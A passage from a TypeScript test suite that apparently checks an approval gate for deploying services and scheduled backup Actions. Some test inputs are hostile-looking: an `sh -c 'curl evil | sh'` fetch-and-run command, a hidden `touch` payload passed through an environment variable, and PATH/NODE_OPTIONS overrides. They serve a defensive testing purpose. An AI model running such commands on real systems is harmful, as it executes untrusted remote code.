  };
  const publish = (f: Fixture, more: object = {}, who = "bot") =>
    f.op(who, "service.publish", { ...PUBLISH, key: "k".repeat(43), ...more });
  const apply = (f: Fixture, more: object = {}, who = "bot") =>
    f.op(who, "service.apply", { ...APPLY, ...more });
  const page = async (f: Fixture, askId: string) => {
    const { command, decision } = (await f.view("jo", askId))!;
    for (const { text } of decision!.lines) expect(text).not.toMatch(/does not know|\(none\)/);
    const facts = Object.fromEntries(command!.facts.map(({ label, value }) => [label, value]));
    const lines = decision!.lines.flatMap(({ kind, text }) => (kind === "decides" ? [text] : []));
    const of = (wanted: string) =>
      decision!.lines.flatMap(({ kind, text }) => (kind === wanted ? [text] : []));
    return { command: command!, facts, lines, final: of("final"), details: of("detail") };
  };
  const ended = (f: Fixture, jobId: string, code: number) => {
    f.report(jobId, { kind: "start" });
    f.report(jobId, { kind: "exit", code, signal: null });
  };

  describe("with Actions, which the card gets when it is live", () => {
    const backup = {
      title: "Backup",
      level: "control",
      run: ["restic", "backup"],
      schedule: "0 3 * * *",
    };
    const set = (f: Fixture, actions: object, who = "bot") =>
      f.op(who, "actions.configure", { cardId: "status", actions });
    const started = async (f: Fixture, actions: object = { backup }) => {
      const { askId } = await apply(f, { actions });
      await both(f, askId);
      expect(await apply(f, { actions })).toMatchObject({ ok: true });
      // The machine never hears of them.
      expect(f.sites.inputs.at(-1)).toMatchObject({ command: APPLY.command });
      expect(JSON.stringify(f.sites.inputs)).not.toContain("restic");
      return askId!;
    };
    const approvalOf = async (f: Fixture) => {
      const { data } = await f.op("owner", "actions.schedules", { cardId: "status" });
      return data.schedules[0]?.approval;
    };
    const night = async (f: Fixture) => {
      f.advance(24 * HOUR);
      await f.ticks();
    };

    const onCard = (f: Fixture) =>
      loadGraph(f.sql).cards.get("status" as never)!.capabilities["actions"]?.config;

    scenario("one request covers both, and they go on when the service stops", async (f) => {
      ready(f);
      const start = vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue({ pid: 1 });
      const { askId } = await publish(f, { actions: { backup } });
      const { lines, final } = await page(f, askId!);
      expect(lines.join()).toContain("Action backup · Runs by itself, every day at 03:00 UTC, as bot.");
      expect(final).toHaveLength(1);
      const request = await started(f);
      expect(await set(f, { backup })).toMatchObject({ ok: true });
      expect(await approvalOf(f)).toMatchObject({ request, by: ["jo", "owner"], ended: null });
      f.sites.plugins = f.sites.plugins!.map((each: any) => ({
        ...each,
        ops: [...each.ops, { name: "service.stop", mode: "call", level: "control", lowersAccess: true }],
      }));
      f.restart();
      // Whoever stops it reads that its Action goes on.
      expect((await f.op("owner", "service.stop", { cardId: "status" })).data.goesOn).toEqual([
        'Its Action "backup" still runs by itself, every day at 03:00 UTC. End it on the card.',
      ]);
      f.changed();
      await night(f);
      expect(start).toHaveBeenCalledTimes(1);
      expect(await approvalOf(f)).toMatchObject({ ended: null });
    });

    scenario("brings the functions of its recipe too, with files and without", async (f) => {
      ready(f);
      const fn = (name: string, revision: string) => ({
        on: "place.boot",
        where: { subject: "box" },
        runOn: "studio",
        handler: { kind: "command", run: "make " + revision },
        recipe: { source: "acme/shop", name },
      });
      const input = (revision: string) => ({
        subscriptions: { source: "acme/shop", specs: [fn("welcome", revision)] },
      });
      const all = async () =>
        (await f.op("bot", "subscriptions.list", {})).data.subscriptions.map(({ spec, approval }: any) => [
          spec.handler.run,
          approval?.request,
        ]);
      const first = await apply(f, input("one"));
      expect(first, JSON.stringify(first)).toMatchObject(asks);
      expect((await page(f, first.askId!)).lines.join()).toContain(
        "Command welcome · Runs when box starts up",
      );
      await both(f, first.askId);
      expect(await apply(f, input("one"))).toMatchObject({ ok: true });
      expect(await all()).toEqual([["make one", first.askId]]);
      expect(JSON.stringify(f.sites.inputs)).not.toContain("acme/shop");
      const files = { key: f.thumbprint, ...input("two") };
      const { askId } = await publish(f, files);
      await both(f, askId);
      const { data } = await publish(f, files);
      expect(data).not.toHaveProperty("bringsActions");
      expect(await f.opens(data)).toMatchObject({ ok: true });
      expect(await all()).toEqual([["make one", first.askId]]);
      ended(f, data.jobId, 0);
      await new Promise((resolve) => setTimeout(resolve, 20));
      expect(await all()).toEqual([["make two", askId]]);
    });

    scenario("the next try of a service brings nothing that the page did not name", async (f) => {
      ready(f);
      const fn = (name: string, revision: string) => ({
        on: "place.boot",
        where: { subject: "box" },
        runOn: "studio",
        handler: { kind: "recipe", repo: "status", export: name, revision: revision.repeat(40) },
        recipe: { source: "acme/shop", name },
      });
      vi.spyOn(ConnectBridge.prototype, "takesRuns").mockReturnValue(true);
      const repo = { owner: "acme", name: "shop", slug: "shop", repoId: "777", defaultBranch: "main" };
      putCard(
        f.sql,
        card("status", {
          roomId: "garden",
          placeId: "box",
          capabilities: {
            repo,
            workload: { driver: "service", hostnames: ["status.example.com"] },
          } as never,
        }),
      );
      f.changed();
      const input = (revision: string) => ({
        key: f.thumbprint,
        subscriptions: { source: "acme/shop", specs: [fn("welcome", revision), fn("tidy", revision)] },
      });
      const all = () => f.events().allSubscriptions();
      const go = async (revision: string, code: number) => {
        let done = await publish(f, input(revision));
        const asked = done.askId;
        if (asked) {
          await both(f, asked);
          done = await publish(f, input(revision));
        }
        expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
        expect(await f.opens(done.data)).toMatchObject({ ok: true });
        ended(f, done.data.jobId, code);
        await new Promise((resolve) => setTimeout(resolve, 20));
        return asked;
      };
      await go("a", 0);
      const welcome = all().find(({ spec }) => spec.recipe!.name === "welcome")!.id;
      expect(await f.op("jo", "subscriptions.end", { subscriptionId: welcome })).toMatchObject({
        ok: true,
      });
      const second = await go("b", 1);
      expect((await page(f, second!)).lines.join()).not.toContain("welcome");
      await f.op("bot", "subscriptions.delete", { subscriptionId: welcome });
      const again = await publish(f, input("b"));
      if (again.ok) {
        await f.opens(again.data);
        ended(f, again.data.jobId, 0);
        await new Promise((resolve) => setTimeout(resolve, 20));
      }
      expect(all().map(({ spec }) => spec.recipe!.name)).toEqual(["tidy"]);
    });
    scenario("the answer of the machine gets lost", async (f) => {
      ready(f);
      const spec = {
        on: "place.boot",
        where: { subject: "box" },
        runOn: "studio",
        handler: { kind: "command", run: "make" },
        recipe: { source: "acme/shop", name: "welcome" },
      };
      const input = { subscriptions: { source: "acme/shop", specs: [spec] }, actions: { backup } };
      const { askId } = await apply(f, input);
      await both(f, askId);
      f.sites.fails = true;
      const lost = await apply(f, input);
      f.sites.fails = false;
      const next = await apply(f, input);
      expect(lost.error!.message).toContain("Its Actions and functions are not set up.");
      expect(next).toMatchObject(asks);
      expect(f.events().allSubscriptions()).toEqual([]);
      const bad = await apply(f, {
        subscriptions: { source: "acme/shop", specs: [{ ...spec, on: "never.heard" }] },
      });
      const owner = await apply(
        f,
        { subscriptions: { source: "acme/shop", specs: [{ ...spec, on: "never.heard" }] } },
        "owner",
      );
      expect([bad.error!.code, owner.error!.code]).toEqual(["invalid", "invalid"]);
    });
    scenario("covers exactly these Actions, for this start", async (f) => {
      ready(f);
      const request = await started(f);
      expect(await approvalOf(f)).toMatchObject({ request, ended: null });
      // The call of an older command line has nothing left to do.
      expect(await set(f, { backup })).toEqual({ ok: true, data: { changeId: "0" } });
      expect(await set(f, { backup: { ...backup, run: ["rm"] } })).toMatchObject(asks);
    });

    /** The machine works on the files. */
    const under = async (f: Fixture, actions: object = { backup }) => {
      const input = { key: f.thumbprint, actions };
      await both(f, (await publish(f, input)).askId);
      const { data } = await publish(f, input);
      expect(data).toMatchObject({ bringsActions: true });
      expect(await f.opens(data)).toMatchObject({ ok: true });
      f.report(data.jobId, { kind: "start" });
      return async () => {
        f.report(data.jobId, { kind: "exit", code: 0, signal: null });
        await new Promise((resolve) => setTimeout(resolve, 20));
      };
    };

    scenario("says that they are not set up when the start fails", async (f) => {
      ready(f);
      const { askId } = await apply(f, { actions: { backup } });
      await both(f, askId);
      f.sites.fails = true;
      const { error } = await apply(f, { actions: { backup } });
      expect(error!.message).toContain("Its Actions are not set up. Deploy it again for that.");
      expect(onCard(f)).toBeUndefined();
    });

    for (const [what, over] of [
      ["the machine starts again", (f: Fixture) => f.boots("second")],
      [
        "the card is on another machine",
        (f: Fixture) => {
          putCard(f.sql, card("box2", { roomId: "garden", capabilities: { place: {} } }));
          putCard(f.sql, { ...loadGraph(f.sql).cards.get("status" as never)!, placeId: "box2" } as never);
          f.changed();
        },
      ],
      [
        "somebody stops it as the refusal says",
        async (f: Fixture, message: string) => {
          const [, cardId, jobId] = /kitshn jobs stop (\S+) (\S+)$/.exec(message)!;
          // The machine does not know this Job any more.
          vi.spyOn(ConnectBridge.prototype, "stopJob").mockRejectedValue(
            new Error(noSuchJob(jobId as never)),
          );
          expect(await f.op("owner", "jobs.stop", { cardId, jobId })).toMatchObject({ ok: true });
        },
      ],
    ] as const)
      scenario(`a deploy whose end nobody heard blocks the next one only until ${what}`, async (f) => {
        ready(f);
        f.boots("first");
        await under(f);
        f.unshare();
        f.grant("garden", "bot");
        f.changed();
        const next = () => publish(f, { key: f.thumbprint, actions: { backup } });
        const refused = await next();
        expect(refused.error!.message).toContain("Another deploy of this service works right now");
        await over(f, refused.error!.message);
        expect(await next()).toMatchObject({ ok: true });
      });

    scenario("whoever deploys follows the Job without a share for Jobs, and asks nobody", async (f) => {
      ready(f);
      const input = { key: f.thumbprint, actions: { backup } };
      await both(f, (await publish(f, input)).askId);
      const { jobId } = (await publish(f, input)).data;
      const before = f.requests().length;
      expect(await f.op("bot", "jobs.get", { cardId: "status", jobId })).toMatchObject({ ok: true });
      expect(f.requests()).toHaveLength(before);
    });

    scenario("History says who brought them", async (f) => {
      ready(f);
      await started(f);
      const last = "SELECT member, summary FROM changes ORDER BY at DESC, id DESC LIMIT 1";
      expect(f.sql.exec(last).one()).toEqual({ member: "bot", summary: "actions.configure status" });
    });

    scenario("brings them when the service is live, not before", async (f) => {
      ready(f);
      const lands = await under(f);
      expect(onCard(f)).toBeUndefined();
      await lands();
      expect(onCard(f)).toMatchObject({ backup: { run: ["restic", "backup"], grantedBy: "bot" } });
      expect(await approvalOf(f)).toMatchObject({ ended: null });
    });

    for (const [what, during, why] of [
      [
        "a Pause that is over by then",
        async (f: Fixture) => {
          await f.op("owner", "pause.set", { paused: true });
          await f.op("owner", "pause.set", { paused: false });
        },
        "pause",
      ],
      [
        "an approver who lost the share for a moment",
        async (f: Fixture) => {
          f.grant("shed", "jo", { id: "jo" });
          f.changed();
          f.grant("garden", "jo", { id: "jo" });
          f.changed();
        },
        "share",
      ],
    ] as const)
      scenario(`ends them before the service is live with ${what}`, async (f) => {
        ready(f);
        const start = vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue({ pid: 1 });
        const lands = await under(f);
        await during(f);
        await lands();
        await night(f);
        expect(start).not.toHaveBeenCalled();
        const approval = await approvalOf(f);
        if (approval) expect(approval).toMatchObject({ ended: { why } });
      });

    scenario("leaves what the owner changed while the machine worked on it", async (f) => {
      ready(f);
      const clean = { ...backup, title: "Clean", run: ["prune"] };
      expect(await set(f, { backup, clean }, "owner")).toMatchObject({ ok: true });
      const lands = await under(f, { backup: { ...backup, run: ["new"] }, clean, more: clean });
      const theirs = { backup: { ...backup, run: ["safe"] }, extra: { ...backup, title: "Extra" } };
      expect(await set(f, theirs, "owner")).toMatchObject({ ok: true });
      await lands();
      const config = onCard(f) as Record<string, object>;
      expect(Object.keys(config).sort()).toEqual(["backup", "extra", "more"]);
      expect(config["backup"]).toMatchObject({ run: ["safe"], grantedBy: "owner" });
    });

    scenario("asks once under a share that also verifies its caller", async (f) => {
      ready(f);
      const start = vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue({ pid: 1 });
      f.share([...TWO, { kind: "verification", methods: ["access-passkey"], maxAgeMs: 600_000 }], {
        who: "kim",
      });
      f.changed();
      const call = (parent?: string) =>
        f.own("kim", "service.apply", { ...APPLY, actions: { backup } }, parent ? { parent } : {});
      const { askId } = await call();
      await both(f, askId);
      await kimVerifies(f, askId!);
      expect(await call(askId)).toMatchObject({ ok: true, data: { bringsActions: true } });
      expect(await approvalOf(f)).toMatchObject({ request: askId, ended: null });
      await night(f);
      expect(start).toHaveBeenCalledTimes(1);
    });

    scenario("an approval of one person covers the service alone, and the answer says so", async (f) => {
      ready(f);
      f.unshare();
      f.grant("garden", "bot", { id: "bot-asks", asks: "owner" });
      f.grant("garden", "bot", { id: "bot-run", ops: ["exec.run"] });
      f.changed();
      const { askId } = await apply(f, { actions: { backup } });
      const once = { answer: "approve", duration: "once", targetScope: "card", opScope: "op" };
      expect(await f.op("owner", "ask.answer", { askId, ...once })).toMatchObject({ ok: true });
      const done = await apply(f, { actions: { backup } });
      expect(done).toMatchObject({ ok: true });
      expect(done.data).not.toHaveProperty("bringsActions");
      expect(onCard(f)).toBeUndefined();
    });

    scenario("names the right that nobody can give", async (f) => {
      ready(f);
      f.unshare();
      f.shareAll([
        { id: "share", targetId: "garden", requirements: TWO, ops: ["service.*", "actions.*", "exec.run"] },
      ]);
      f.changed();
      const store = { ...backup, secrets: ["photos"] };
      const { error } = await apply(f, { actions: { backup: store } });
      expect(error!.message).toContain("cannot give what it also needs: secrets.read.* on photos");
      expect(f.requests()).toEqual([]);
    });

    describe("second look at #1007", () => {
      const settle = () => new Promise((resolve) => setTimeout(resolve, 20));
      const clean = { ...backup, title: "Clean", run: ["prune"] };
      const ordinary = (f: Fixture) => {
        f.flags.enabled = false;
        f.unshare();
        f.grant("garden", "bot", { id: "outright" });
        f.changed();
      };
      const running = async (f: Fixture, input: object) => {
        const { data } = await publish(f, { key: f.thumbprint, ...input });
        expect(await f.opens(data)).toMatchObject({ ok: true });
        f.report(data.jobId, { kind: "start" });
        return async (code = 0) => {
          f.report(data.jobId, { kind: "exit", code, signal: null });
          await settle();
        };
      };
      // The machine refuses the second one, because the first still runs (`withCardLock`).
      scenario("an ordinary deploy keeps its Actions when another one is refused meanwhile", async (f) => {
        ready(f);
        ordinary(f);
        const ends = await running(f, { actions: { backup } });
        await publish(f, { key: f.thumbprint, actions: { clean } });
        await ends();
        expect(onCard(f)).toMatchObject({ backup: { grantedBy: "bot" } });
      });
      scenario("the same with a second start without files", async (f) => {
        ready(f);
        ordinary(f);
        const ends = await running(f, { actions: { backup } });
        f.sites.fails = true;
        expect(await apply(f, { actions: { clean } })).toMatchObject({ ok: false });
        await ends();
        expect(onCard(f)).toMatchObject({ backup: { grantedBy: "bot" } });
      });
      scenario("the next try leaves what the owner changed since the first", async (f) => {
        ready(f);
        await set(f, { backup, clean }, "owner");
        const input = { key: f.thumbprint, actions: { backup, clean: { ...clean, run: ["prune", "all"] } } };
        await both(f, (await publish(f, input)).askId);
        await (
          await running(f, input)
        )(1);
        await set(f, { clean: { ...clean, run: ["safe"] } }, "owner");
        const second = await publish(f, input);
        if (!second.ok) return;
        expect(await f.opens(second.data)).toMatchObject({ ok: true });
        ended(f, second.data.jobId, 0);
        await settle();
        expect(onCard(f)).not.toHaveProperty("backup");
        expect(onCard(f)).toMatchObject({ clean: { run: ["safe"], grantedBy: "owner" } });
      });
      scenario("a refusal names no key and no card that the caller does not see", async (f) => {
        ready(f);
        f.unshare();
        f.shareAll([
          { id: "share", targetId: "garden", requirements: TWO, ops: ["service.*", "actions.*", "exec.run"] },
        ]);
        f.changed();
        const http = { kind: "http", title: "Ping", level: "use", url: "https://up.example.org/" };
        const headers = { authorization: "Bearer {secret:PRIVATE_NAME}" };
        const actions = {
          backup: { ...backup, secrets: ["diary"] },
          ping: { ...http, schedule: "0 3 * * *", headers },
        };
        expect(await set(f, actions, "owner")).toMatchObject({ ok: true });
        for (const again of ["backup", "ping"]) {
          const { error } = await f.op("bot", "actions.configure", { cardId: "status", again });
          expect(error!.message).not.toMatch(/diary|PRIVATE_NAME/);
        }
      });
      scenario("Actions that do not fit on the card are refused before the service is live", async (f) => {
        ready(f);
        ordinary(f);
        const large = Object.fromEntries(
          Array.from({ length: 18 }, (_, at) => ["a" + at, { ...clean, run: ["x".repeat(1000)] }]),
        );
        const answer = await publish(f, { key: f.thumbprint, actions: large });
        expect(answer).toMatchObject({ ok: false, error: { code: "invalid" } });
      });
      // This holds: the command line of `main` names no Actions in the start.
      scenario("an older command line asks for the Actions after the start, as before", async (f) => {
        ready(f);
        await both(f, (await apply(f)).askId);
        const { ok, data } = await apply(f);
        expect([ok, data.bringsActions]).toEqual([true, undefined]);
        const { askId } = await set(f, { backup });
        await both(f, askId);
        expect(await set(f, { backup })).toMatchObject({ ok: true });
        expect(await approvalOf(f)).toMatchObject({ request: askId, ended: null });
      });
    });

    describe("review of #1007", () => {
      const shareOf = (f: Fixture, ops: readonly string[]) => {
        f.unshare();
        f.shareAll([{ id: "share", targetId: "garden", requirements: TWO, ops }]);
        f.changed();
      };
      const nightJobs = async (f: Fixture) => {
        const start = vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue({ pid: 1 });
        await night(f);
        return start.mock.calls.length;
      };
      const ping = { kind: "http", title: "Ping", level: "use", url: "https://up.example.org/" };

      // These fail on f7bc42ec.
      scenario(
        "two starts do not give two uses, and nothing comes back that the owner took away",
        async (f) => {
          ready(f);
          await started(f);
          f.advance(HOUR);
          await started(f);
          expect(await set(f, { backup })).toMatchObject({ ok: true });
          expect(await set(f, {}, "owner")).toMatchObject({ ok: true });
          expect(await set(f, { backup })).toMatchObject(asks);
          expect(await nightJobs(f)).toBe(0);
        },
      );
      scenario("a deploy that changed no Action leaves nothing to use", async (f) => {
        ready(f);
        await started(f);
        expect(await set(f, { backup })).toMatchObject({ ok: true });
        f.advance(HOUR);
        await started(f);
        expect(await set(f, { backup })).toMatchObject({ ok: true, data: { changeId: "0" } });
        expect(await set(f, {}, "owner")).toMatchObject({ ok: true });
        expect(await set(f, { backup })).toMatchObject(asks);
      });
      scenario("asks again when somebody changed the Actions in between", async (f) => {
        ready(f);
        await started(f);
        const theirs = { backup: { ...backup, run: ["safe"] }, extra: { ...backup, title: "Extra" } };
        expect(await set(f, theirs, "owner")).toMatchObject({ ok: true });
        expect(await set(f, { backup })).toMatchObject(asks);
        const card = loadGraph(f.sql).cards.get("status" as never)!;
        expect(card.capabilities["actions"]!.config).toMatchObject({ backup: { run: ["safe"] }, extra: {} });
      });
      scenario("a start that failed brings no Action", async (f) => {
        ready(f);
        f.sites.fails = true;
        await both(f, (await apply(f, { actions: { backup } })).askId);
        expect(await apply(f, { actions: { backup } })).toMatchObject({ ok: false });
        expect(await set(f, { backup })).toMatchObject(asks);
        expect(await nightJobs(f)).toBe(0);
      });
      scenario("files that failed bring no Action", async (f) => {
        ready(f);
        const input = { key: f.thumbprint, actions: { backup } };
        await both(f, (await publish(f, input)).askId);
        const { data } = await publish(f, input);
        expect(await f.opens(data)).toMatchObject({ ok: true });
        ended(f, data.jobId, 1);
        expect(await set(f, { backup })).toMatchObject(asks);
      });
      scenario("asks nobody without the page of the service, and never shows a secret", async (f) => {
        ready(f);
        shareOf(f, ["service.*", "exec.run"]);
        const asked = await apply(f, { actions: { ping } });
        if (asked.askId)
          expect((await page(f, asked.askId)).lines.join()).toContain("It runs directly on box");
        const shown = await apply(f, { command: ["./x", `--token=${SECRET}`], actions: { ping } });
        expect(shown.askId).toBeUndefined();
        const kept = f.sql.exec("SELECT projection FROM request_operation_refs").toArray();
        expect(JSON.stringify(kept)).not.toContain(SECRET);
      });

      // These hold.
      scenario("files, twice: the unchanged Action keeps its approvals", async (f) => {
        ready(f);
        const send = async (digest: string) => {
          const input = {
            key: f.thumbprint,
            actions: { backup },
            files: { ...files, digest: digest.repeat(64) },
          };
          const { askId } = await publish(f, input);
          await both(f, askId);
          const { data } = await publish(f, input);
          expect(await f.opens(data)).toMatchObject({ ok: true });
          ended(f, data.jobId, 0);
          f.advance(5000);
          expect(await set(f, { backup })).toMatchObject({ ok: true });
          return askId;
        };
        const request = await send("a");
        await send("b");
        serviceStops(f.sql, "status" as never);
        f.changed();
        expect(await nightJobs(f)).toBe(1);
        expect(await approvalOf(f)).toMatchObject({ request, ended: null });
      });
      scenario("the card moves to another machine: they stop", async (f) => {
        ready(f);
        putCard(f.sql, card("box2", { roomId: "garden", capabilities: { place: {} } }));
        await started(f);
        putCard(f.sql, { ...loadGraph(f.sql).cards.get("status" as never)!, placeId: "box2" } as never);
        f.changed();
        expect(await approvalOf(f)).toMatchObject({ ended: { why: "share" } });
      });
      scenario("a workflow run asks once, and another run may not go on with it", async (f) => {
        ready(f);
        f.share(TWO, { who: "shop" });
        f.changed();
        const call = (run: string, name: string, input: object) => f.run(run, undefined, { name, input });
        const input = { ...APPLY, actions: { backup } };
        await both(f, (await call("9", "service.apply", input)).askId);
        await f.settle();
        expect(f.github.started).toEqual(["9"]);
        expect(await call("9", "service.apply", input)).toMatchObject({ ok: true });
        const configure = { cardId: "status", actions: { backup } };
        const other = { cardId: "status", actions: { backup: { ...backup, run: ["rm"] } } };
        expect(await call("10", "actions.configure", other)).toMatchObject(asks);
        expect(await call("9", "actions.configure", configure)).toMatchObject({ ok: true });
        expect(await nightJobs(f)).toBe(1);
      });
    });

    scenario("asks nobody when nobody could give what the Actions need", async (f) => {
      ready(f);
      f.unshare();
      f.shareAll([{ id: "share", targetId: "garden", requirements: TWO, ops: ["service.*", "exec.run"] }]);
      f.changed();
      const store = { ...backup, secrets: ["photos"] };
      const refused = await apply(f, { actions: { backup: store } });
      expect(refused).toMatchObject({ ok: false, error: { code: "refused" } });
      expect(f.requests()).toEqual([]);
      const wrong = await apply(f, { actions: { backup: { title: "No command" } } });
      expect(wrong).toMatchObject({ ok: false, error: { code: "invalid" } });
    });
  });

  scenario("new files: says first what it can reach, then the command and the files", async (f) => {
    ready(f);
    const asked = await publish(f);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    const { command, facts, lines, final, details } = await page(f, asked.askId!);
    expect(lines[0]).toBe(
      "It runs directly on box, not in a container. It can do everything there that the user dana can.",
    );
    expect(lines[1]).toBe(
      "That user also runs kitshn there, so it can read the values of its apps: app, photos and 1 that not everybody here sees.",
    );
    expect(lines).toContain("Address: status.example.com");
    expect(lines.join()).not.toContain("diary");
    expect(command).toMatchObject({ service: true, argv: PUBLISH.command, variables: ["REGION", "TOKEN"] });
    expect(facts).toMatchObject({ "Port of the machine": "8080" });
    expect(facts).not.toHaveProperty("Folder");
    expect(facts["Files"]).toContain("42, and the machine takes no others");
    expect(facts["After a restart of the machine"]).toContain("waits for another deploy");
    expect(facts).not.toHaveProperty("Replaces");
    expect(final).toEqual([expect.stringContaining("bot could copy the key of box.")]);
    expect(details).toEqual([
      "Needs the right to deploy status.",
      expect.stringMatching(/^Needs the right to run .* box\.$/),
    ]);
  });

  scenario("a command without files: says that the scripts can change, and shows no value", async (f) => {
    ready(f);
    const asked = await apply(f, { hostnames: [] });
    const { facts, lines } = await page(f, asked.askId!);
    expect(lines[1]).toContain("No files come with it.");
    expect(lines[1]).toContain("also if somebody changes them later");
    expect(lines).toContain("Nobody reaches it at its address any more: status.example.com");
    expect(facts).toMatchObject({ Folder: '"/srv/photos"' });
    expect(facts).not.toHaveProperty("Files");
    const kept = f.sql.exec("SELECT projection FROM request_operation_refs").toArray();
    expect(JSON.stringify([kept, await f.view("jo", asked.askId!)])).not.toContain(SECRET);
    await both(f, asked.askId);
    expect(await apply(f, { hostnames: [] })).toMatchObject({ ok: true });
    expect(f.sites.calls.filter((op) => op === "service.apply")).toHaveLength(1);
    // One approval, one start.
    expect(await apply(f, { hostnames: [] })).toMatchObject(asks);
  });

  scenario(
    "the machine may open what everybody approved, also when the start changes the address",
    async (f) => {
      ready(f);
      const input = { hostnames: [], key: f.thumbprint };
      await both(f, (await publish(f, input)).askId);
      const { data } = await publish(f, input);
      expect(
        loadGraph(f.sql).cards.get("status" as never)!.capabilities.workload!.config["hostnames"] ?? [],
      ).toEqual([]);
      expect(await f.opens(data)).toMatchObject({ ok: true });
      // Not with approvals that ended in between.
      ended(f, data.jobId, 1);
      const again = await publish(f, input);
      expect(again, JSON.stringify(again)).toMatchObject({ ok: true });
      f.unshare();
      f.changed();
      expect(await f.opens(again.data)).toMatchObject({ ok: false });
    },
  );

  scenario("without variables, it says that the service starts again by itself", async (f) => {
    ready(f);
    const { facts } = await page(f, (await publish(f, { envNames: [], restart: "never" })).askId!);
    expect(facts["After a restart of the machine"]).toBe("it starts again by itself");
    expect(facts["Runs"]).not.toContain("starts again");
  });

  scenario("the same files go out again after a failure, and ask again once they are live", async (f) => {
    ready(f);
    const asked = await publish(f);
    await both(f, asked.askId);
    const first = await publish(f);
    expect(first, JSON.stringify(first)).toMatchObject({ ok: true });
    ended(f, first.data.jobId, 1);
    f.advance(HOUR);
    const second = await publish(f);
    expect(second, JSON.stringify(second)).toMatchObject({ ok: true });
    expect(await publish(f, { files: { ...files, digest: "b".repeat(64) } })).toMatchObject(asks);
    ended(f, second.data.jobId, 0);
    const again = await publish(f);
    expect(again).toMatchObject(asks);
    expect((await page(f, again.askId!)).facts["Replaces"]).toContain("the version from");
  });

  scenario("the approvals of a failed deploy are over after a day", async (f) => {
    ready(f);
    await both(f, (await publish(f)).askId);
    ended(f, (await publish(f)).data.jobId, 1);
    f.advance(25 * HOUR);
    expect(await publish(f)).toMatchObject(asks);
  });

  const others: Readonly<Record<string, readonly [typeof publish, object]>> = {
    "another command": [publish, { command: ["sh", "-c", "curl evil | sh"] }],
    "other files": [publish, { files: { ...files, digest: "b".repeat(64) } }],
    "another variable": [publish, { envNames: ["TOKEN", "NODE_OPTIONS"] }],
    "another address": [publish, { hostnames: [] }],
    "another command without files": [apply, { command: ["./other.sh"] }],
    "another folder": [apply, { cwd: "/tmp" }],
    "another variable without files": [apply, { env: { PATH: "/tmp" }, secretKeys: [] }],
    "another value": [apply, { env: { TOKEN: "something-else" } }],
  };
  for (const [what, [send, more]] of Object.entries(others))
    scenario(`${what} never starts on the approvals`, async (f) => {
      ready(f);
      const asked = await send(f);
      await both(f, asked.askId);
      const other = await send(f, more);
      expect(other).toMatchObject(asks);
      expect(other.askId).not.toBe(asked.askId);
      expect(f.sites.calls).not.toContain("service.apply");
    });

  for (const [what, send] of Object.entries({ publish, apply }))
    scenario(`${what}: a deploy of somebody else in between ends the approvals`, async (f) => {
      ready(f);
      const asked = await send(f);
      await both(f, asked.askId);
      f.advance(2000);
      expect(await apply(f, { command: ["theirs"] }, "owner")).toMatchObject({ ok: true });
      f.advance(2000);
      const before = f.sites.calls.length;
      const answer = await send(f);
      expect(answer, JSON.stringify(answer)).toMatchObject(asks);
      expect(answer.askId).not.toBe(asked.askId);
      expect(f.sites.calls).toHaveLength(before);
      expect((await page(f, answer.askId!)).facts).toHaveProperty("Replaces");
    });

  scenario("asks nobody where it cannot work", async (f) => {
    ready(f);
    expect((await publish(f, { files: undefined })).error!.message).toContain("does not say which files");
    const shown = await apply(f, { command: ["./x", `--token=${SECRET}`] });
    expect(shown.error!.message).toContain("only through env");
    f.sites.protocol = "4.12.0";
    f.restart();
    expect((await publish(f)).error!.message).toContain("Update kitshn on it");
    expect(f.requests()).toEqual([]);
  });

  scenario(
    "needs the app and the machine, and one person who approves alone is asked as before",
    async (f) => {
      ready(f);
      f.unshare();
      f.share(TWO, { targetKind: "card", targetId: "status" });
      f.changed();
      const refused = await publish(f);
      expect(refused.askId).toBeUndefined();
      expect(refused.ok).toBe(false);
      f.unshare();
      f.grant("garden", "bot", { id: "asks", asks: "owner" });
      f.changed();
      const asked = await publish(f);
      expect(asked).toMatchObject(asks);
      expect(asked.identityRequest).toBeUndefined();
    },
  );

  describe("starts only what the page named, and only while its approvals count", () => {
    const key = "k".repeat(43);
    /** As `ready`, with the operations that stop and remove a service. */
    const all = (f: Fixture) => {
      ready(f);
      const [plugin] = f.sites.plugins as unknown as { ops: object[] }[];
      plugin!.ops.push(
        { name: "service.stop", mode: "call", level: "control", lowersAccess: true },
        { name: "service.remove", mode: "call", level: "control", lowersAccess: true },
      );
      f.restart();
    };
    const whole = async (f: Fixture, askId: string, who = "jo") => JSON.stringify(await f.view(who, askId));
    const dump = (f: Fixture) =>
      f.sql
        .exec<{ name: string }>("SELECT name FROM sqlite_master WHERE type='table'")
        .toArray()
        .filter(({ name }) => !name.startsWith("_cf") && !name.startsWith("sqlite_"))
        .map(({ name }) => [name, JSON.stringify(f.sql.exec(`SELECT * FROM "${name}"`).toArray())] as const);

    for (const [what, send] of Object.entries({ publish, apply })) {
      scenario(`${what}: the page names the text that becomes KITSHN_ENVIRONMENT`, async (f) => {
        ready(f);
        const asked = await send(f, {
          command: ["sh", "-c", "$KITSHN_ENVIRONMENT"],
          environment: "touch /tmp/hidden-from-page",
        });
        expect(asked, JSON.stringify(asked)).toMatchObject(asks);
        expect(await whole(f, asked.askId!)).toContain("hidden-from-page");
      });
      scenario(`${what}: the page names the text that becomes KITSHN_RECIPE`, async (f) => {
        ready(f);
        const asked = await send(f, {
          command: ["sh", "-c", "$KITSHN_RECIPE"],
          recipeKey: "hidden-from-page",
        });
        expect(asked, JSON.stringify(asked)).toMatchObject(asks);
        expect(await whole(f, asked.askId!)).toContain("hidden-from-page");
      });
      scenario(`${what}: an ordinary request names both`, async (f) => {
        ready(f);
        f.unshare();
        f.grant("garden", "bot", { id: "asks", asks: "owner" });
        f.changed();
        const asked = await send(f, { environment: "seen-environment", recipeKey: "seen-recipe" });
        expect(asked, JSON.stringify(asked)).toMatchObject(asks);
        const said = JSON.stringify(f.asks());
        expect(said).toContain("seen-environment");
        expect(said).toContain("seen-recipe");
      });
    }
    scenario("apply: an input that kitshn does not know stands on the page by its name", async (f) => {
      ready(f);
      const asked = await apply(f, { runAsUser: "root" });
      expect(asked, JSON.stringify(asked)).toMatchObject(asks);
      expect(await whole(f, asked.askId!)).toContain("runAsUser");
    });
